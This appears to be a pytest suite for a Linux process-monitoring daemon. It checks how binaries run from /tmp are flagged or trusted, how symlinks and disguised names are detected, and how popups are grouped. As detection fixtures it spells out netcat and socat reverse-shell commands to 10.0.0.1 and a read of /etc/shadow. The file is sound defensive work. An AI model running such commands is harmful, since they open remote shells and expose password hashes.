"""Developer work in /tmp is not an alert; honest reports about what was (not) stopped."""
# ruff: noqa: S108, S603 - temp paths are the subject; the programs run are fixtures

from __future__ import annotations

import os
import subprocess
import tempfile
import time
from pathlib import Path

import pytest

from aegisx_api.protect.builds import BuildLog
from aegisx_api.protect.chain import event_findings
from aegisx_api.protect.config import ProtectConfig
from aegisx_api.protect.daemon import Guardian, PopupAnswer, Popups, read_events
from aegisx_api.protect.execstream import ExecEvent
from aegisx_api.protect.facts import capture_facts
from aegisx_api.protect.procscan import Finding, ProcInfo, _script_path

GONE = 4_000_000  # above pid_max: never a real process


def ev(pid: int, executable: str, *argv: str, **facts: object) -> ExecEvent:
    facts.setdefault("exe_real", executable)
    return ExecEvent(pid, GONE, os.geteuid(), executable, argv or (executable,), 0,
                     time.monotonic(), **facts)  # type: ignore[arg-type]


@pytest.fixture
def guardian(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Guardian:
    for name in ("XDG_CONFIG_HOME", "XDG_STATE_HOME", "XDG_DATA_HOME"):
        monkeypatch.setenv(name, str(tmp_path / name.lower()))
    popups = Popups(enabled=False)
    shown: list[tuple[str, str]] = []

    def show(title: str, body: str, *, urgency: str = "critical", **_: object) -> bool:
        shown.append((urgency, title))
        return True

    monkeypatch.setattr(popups, "show", show)
    made = Guardian(ProtectConfig(watch_dirs=[], temp_dirs=[]).validate(), popups=popups,
                    verbose=False)
    made.shown = shown  # type: ignore[attr-defined]
    return made


@pytest.mark.parametrize("compile_", [
    ev(GONE + 1, "/usr/bin/gcc", "gcc", "/tmp/axb/h.c", "-o", "/tmp/axb/hello"),
    ev(GONE + 1, "/usr/bin/clang", "clang-22", "h.c", "-ohello", cwd="/tmp/axb"),
    ev(GONE + 1, "/usr/bin/go", "go", "build", cwd="/tmp/axb"),
    ev(GONE + 1, "/usr/bin/gcc", "gcc", "-O2", "-o", "/tmp/ax",  # cut short by the kernel event
       build_argv=("gcc", "-O2", "-o", "/tmp/axb/hello", "h.c")),
    ev(GONE + 1, "/usr/lib/golang/pkg/tool/linux_amd64/link",
       "/usr/lib/golang/pkg/tool/linux_amd64/link", "-o", "/tmp/axb/hello"),
])
def test_running_what_was_just_compiled_is_recorded_not_asked(
        guardian: Guardian, compile_: ExecEvent) -> None:
    guardian.handle_exec(compile_)
    guardian.handle_exec(ev(GONE + 2, "/tmp/axb/hello"))
    assert guardian.shown == []  # type: ignore[attr-defined]
    assert read_events(5)[-1]["findings"][0]["rule"] == "CONTEXT_BUILT_HERE"


@pytest.mark.parametrize("earlier", [
    ev(GONE + 1, "/usr/bin/cp", "cp", "/usr/bin/id", "/tmp/axb/hello"),
    ev(GONE + 1, "/tmp/evil/gcc", "gcc", "-o", "/tmp/axb/hello"),  # a "gcc" from /tmp
    ev(GONE + 1, "/usr/bin/gcc", "gcc", "x.c", "-o", "/tmp/axb/other"),
])
def test_anything_else_run_from_a_temp_folder_still_asks(
        guardian: Guardian, earlier: ExecEvent) -> None:
    guardian.handle_exec(earlier)
    guardian.shown.clear()  # type: ignore[attr-defined]
    guardian.done_shown.clear()  # the fake compiler had a popup of its own: judge this one alone
    guardian.handle_exec(ev(GONE + 2, "/tmp/axb/hello"))
    assert [u for u, _ in guardian.shown] == ["critical"]  # type: ignore[attr-defined]


def test_a_built_file_replaced_later_is_no_longer_trusted() -> None:
    log = BuildLog()
    with tempfile.TemporaryDirectory(prefix="axb", dir="/tmp") as folder:
        output = Path(folder, "deps-app-1a2b")
        output.write_text("x")
        linked = Path(folder, "app")
        linked.hardlink_to(output)
        log.observe(ev(1, "/usr/bin/rustc", "rustc", "-o", str(output)))
        assert log.built(str(output)) and log.built(str(linked))  # cargo hard-links its result
        found = log.soften(str(output), [Finding("PROC_EXEC_FROM_TEMP", 70, "trait", ""),
                                         Finding("CODE:X", 90, "code", "")])
        assert [f.rule_id for f in found] == ["CODE:X", "CONTEXT_BUILT_HERE"]
        later = time.time() + 3600
        os.utime(output, (later, later))
        assert not log.built(str(output))


def test_links_in_temp_folders_hide_a_name_or_do_not() -> None:
    def rules(link: str, real: str) -> list[str]:
        return [f.rule_id for f in event_findings(ev(1, link, exe_real=real, run_link=link))]

    assert rules("/tmp/venv/bin/python3", "/usr/bin/python3.14") == []
    assert rules("/tmp/t/sh", "/usr/bin/bash") == []
    assert rules("/tmp/.sys_probe_02", "/usr/bin/uname") == ["PROC_RUN_VIA_TEMP_LINK"]
    assert rules("/tmp/.python3", "/usr/bin/python3.14") == ["PROC_RUN_VIA_TEMP_LINK"]


def test_the_real_program_behind_a_link_and_a_relative_path_is_captured() -> None:
    with tempfile.TemporaryDirectory(prefix="axb", dir="/tmp") as folder:
        link = Path(folder, "probe")
        link.symlink_to("/usr/bin/sleep")
        proc = subprocess.Popen([str(link), "5"], cwd=folder)
        try:
            real = os.path.realpath("/usr/bin/sleep")
            for _ in range(200):
                if os.readlink(f"/proc/{proc.pid}/exe") == real:
                    break
                time.sleep(0.01)
            facts = capture_facts(proc.pid, os.getpid(), ("probe", "5"), "./probe")
        finally:
            proc.kill()
            proc.wait()
    assert facts["exe_real"] == real and facts["run_link"] == str(link)
    assert facts["cwd"] == folder


def test_python_options_with_a_value_are_not_its_script() -> None:
    def script(*argv: str) -> str | None:
        return _script_path(ProcInfo(1, 1, 1000, 1, "/usr/bin/python3", list(argv), "/tmp"))

    assert script("python3", "-W", "ignore::DeprecationWarning", "-c", "print(1)") is None
    assert script("python3", "-X", "dev", "a.py") == "/tmp/a.py"


@pytest.mark.parametrize(("exe", "argv", "rule"), [
    ("/usr/bin/ncat", ["nc", "-e", "/bin/sh", "10.0.0.1", "9"], "NETCAT_EXEC_SHELL_V1"),
    ("/usr/bin/nc.traditional", ["nc", "-e", "/bin/sh", "10.0.0.1", "9"], "NETCAT_EXEC_SHELL_V1"),
    ("/usr/bin/ncat", ["kworker", "-e", "/bin/sh", "10.0.0.1", "9"], "NETCAT_EXEC_SHELL_V1"),
    ("/usr/bin/socat1", ["socat", "tcp-connect:10.0.0.1:9", "exec:/bin/sh,pty"],
     "SOCAT_SHELL_V1"),
    ("/usr/bin/ncat", ["nc", "-z", "10.0.0.1", "80"], None),
    ("/usr/bin/bash", ["sh", "-c", "ls"], None),
])
def test_a_program_is_known_by_its_typed_and_its_file_name(
        guardian: Guardian, exe: str, argv: list[str], rule: str | None) -> None:
    verdict = guardian.inspector.inspect(ProcInfo(GONE, 1, os.geteuid(), 1, exe, argv, "/"))
    assert (rule in [f.rule_id for f in verdict.findings]) if rule else verdict.score < 60


def test_one_line_of_finished_commands_is_one_popup(guardian: Guardian) -> None:
    guardian.handle_exec(ev(GONE + 1, "/var/tmp/first", "/var/tmp/first"))  # 70
    guardian.handle_exec(ev(GONE + 2, "/usr/bin/head", "head", "/etc/shadow"))  # 65
    critical = [u for u, _ in guardian.shown if u == "critical"]  # type: ignore[attr-defined]
    assert len(critical) == 1
    flagged = [e["response"] for e in read_events(10) if e["kind"] == "process_flagged"]
    assert flagged == ["asked", "grouped"]


def test_ending_a_program_that_already_finished_says_so(guardian: Guardian) -> None:
    guardian.handle_answer(PopupAnswer("kill", {
        "kind": "process", "pid": GONE, "start_ticks": 1, "command": "id", "name": "id"}))
    last = read_events(1)[-1]
    assert (last["kind"], last["result"]) == ("kill_failed", "gone")
    assert "không kịp" in guardian.shown[-1][1]  # type: ignore[attr-defined]
